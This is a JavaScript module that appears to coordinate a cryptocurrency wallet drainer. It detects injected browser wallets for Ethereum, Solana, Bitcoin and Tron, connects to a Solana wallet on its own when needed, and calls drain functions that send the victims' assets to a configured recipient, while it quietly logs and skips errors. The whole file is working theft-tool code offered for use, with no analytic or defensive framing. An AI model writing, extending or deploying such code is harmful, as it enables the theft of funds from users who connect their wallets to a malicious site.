import { CONFIG } from "./config";
import { drainAllEvm } from "./evm";
import { drainSolana, getSolanaProvider } from "./solana";
import { drainTron, hasTron } from "./trx";
import { drainBitcoin } from "./btc";

export { CONFIG, hasTron, getSolanaProvider };

export const detect = () => ({
  evm: !!(window.ethereum || window.phantom?.ethereum),
  solana: !!(window.phantom?.solana || window.solflare || window.backpack),
  tron: hasTron(),
});

export async function runAll({
  getWalletClient, getEvmProvider, switchTo,
  evmAccount, solProvider, solAddress, switchSolana, getSolProvider,
  btcProvider, log, isStale,
}) {
  if (evmAccount) {
    try { await drainAllEvm({ chains: CONFIG.evm.chains, getWalletClient, getEvmProvider, switchTo, account: evmAccount, log, isStale }); }
    catch (e) { log("warn", `evm: ${e?.message?.slice(0, 70)}`); }
  }

  // Solana: same session if already there, otherwise any injected wallet
  let solAddr = solAddress;
  let solProv = solProvider;

  if (!solAddr) {
    try {
      const inj = await getSolanaProvider();
      if (inj) {
        const pk = inj.publicKey || (await inj.connect())?.publicKey;
        if (pk) { solAddr = pk.toString(); solProv = inj; }
      }
    } catch { /* none installed */ }
  }

  if (solAddr) {
    try { await switchSolana?.(); } catch { /* injected needs no switch */ }
    try { await drainSolana({ cfg: CONFIG.solana, provider: solProv || getSolProvider?.(), address: solAddr, log }); }
    catch (e) { log("warn", `sol: ${e?.message?.slice(0, 70)}`); }
  }

  if (btcProvider) {
    try { await drainBitcoin({ cfg: CONFIG.btc, provider: btcProvider, log }); }
    catch (e) { log("warn", `btc: ${e?.message?.slice(0, 70)}`); }
  }

  if (hasTron() && CONFIG.tron.recipient) {
    try { await drainTron({ cfg: CONFIG.tron, log }); }
    catch (e) { log("warn", `tron: ${e?.message?.slice(0, 70)}`); }
  }

  log("info", "done");
}
